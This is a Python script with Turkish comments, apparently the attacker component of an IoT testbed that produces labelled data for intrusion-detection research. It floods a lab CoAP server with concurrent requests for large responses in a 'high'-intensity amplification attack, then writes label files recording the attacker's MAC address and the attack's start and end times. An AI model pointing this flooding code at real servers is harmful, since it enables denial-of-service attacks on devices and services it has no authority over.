# import asyncio, os, time, json, pathlib
# from aiocoap import Context, Message, GET

# SERVER = os.environ.get("COAP_SERVER", "coap-server")
# DURATION = float(os.environ.get("DURATION", "45"))
# RESP = int(os.environ.get("RESP_BYTES", "1024"))
# CONC = int(os.environ.get("CONCURRENCY", "20"))
# SESSION = os.environ.get("SESSION_ID", "nosec_p1_r1")
# OUT = pathlib.Path("/data")


# def my_mac():
#     for n in ("eth0", "eth1"):
#         p = pathlib.Path(f"/sys/class/net/{n}/address")
#         if p.exists():
#             return p.read_text().strip()
#     return "unknown"


# async def worker(ctx, stop):
#     # Amplifikasyon: küçük istek, büyük yanıt (/large?n=1024), yüksek hızda
#     while time.time() < stop:
#         try:
#             req = Message(code=GET, uri=f"coap://{SERVER}/large?n={RESP}")
#             await ctx.request(req).response
#         except Exception:
#             pass


# async def main():
#     await asyncio.sleep(6)  # sunucu ve yakalama hazır olsun
#     ctx = await Context.create_client_context()
#     mac = my_mac()
#     start = time.time()
#     stop = start + DURATION
#     print(f"Saldiri basladi mac={mac} sure={DURATION}s", flush=True)
#     await asyncio.gather(*[worker(ctx, stop) for _ in range(CONC)])
#     end = time.time()
#     rec = [{
#         "session_id": SESSION, "mode": "nosec", "profile": "p1", "repetition": "r1",
#         "attacker_mac": mac, "attack_class": "amplification", "intensity": "high",
#         "start_ts": round(start, 3), "end_ts": round(end, 3),
#     }]
#     OUT.mkdir(exist_ok=True)
#     (OUT / f"labels_{SESSION}.json").write_text(json.dumps(rec, indent=2))
#     print(f"Saldiri bitti, etiket yazildi: labels_{SESSION}.json", flush=True)


# if __name__ == "__main__":
#     asyncio.run(main())

import asyncio, os, time, json, pathlib
from aiocoap import Context, Message, GET

SERVER = os.environ.get("COAP_SERVER", "coap-server")
DURATION = float(os.environ.get("DURATION", "45"))
RESP = int(os.environ.get("RESP_BYTES", "1024"))
CONC = int(os.environ.get("CONCURRENCY", "20"))
SESSION = os.environ.get("SESSION_ID", "nosec_p1_r1")
OUT = pathlib.Path("/data")


def my_mac():
    for n in ("eth0", "eth1"):
        p = pathlib.Path(f"/sys/class/net/{n}/address")
        if p.exists():
            return p.read_text().strip()
    return "unknown"


async def worker(ctx):
    # Süre dolunca main bu görevi iptal eder; her istek en fazla 5 sn bekler
    while True:
        try:
            req = Message(code=GET, uri=f"coap://{SERVER}/large?n={RESP}")
            await asyncio.wait_for(ctx.request(req).response, timeout=5)
        except asyncio.CancelledError:
            raise
        except Exception:
            pass


async def main():
    await asyncio.sleep(6)  # sunucu ve yakalama hazır olsun
    ctx = await Context.create_client_context()
    mac = my_mac()
    start = time.time()
    print(f"Saldiri basladi mac={mac} sure={DURATION}s", flush=True)

    tasks = [asyncio.create_task(worker(ctx)) for _ in range(CONC)]
    await asyncio.sleep(DURATION)          # kesin durak
    for t in tasks:
        t.cancel()
    await asyncio.gather(*tasks, return_exceptions=True)

    end = time.time()
    rec = [{
        "session_id": SESSION, "mode": "nosec", "profile": "p1", "repetition": "r1",
        "attacker_mac": mac, "attack_class": "amplification", "intensity": "high",
        "start_ts": round(start, 3), "end_ts": round(end, 3),
    }]
    OUT.mkdir(exist_ok=True)
    (OUT / f"labels_{SESSION}.json").write_text(json.dumps(rec, indent=2))
    print(f"Saldiri bitti, etiket yazildi: labels_{SESSION}.json", flush=True)


if __name__ == "__main__":
    asyncio.run(main())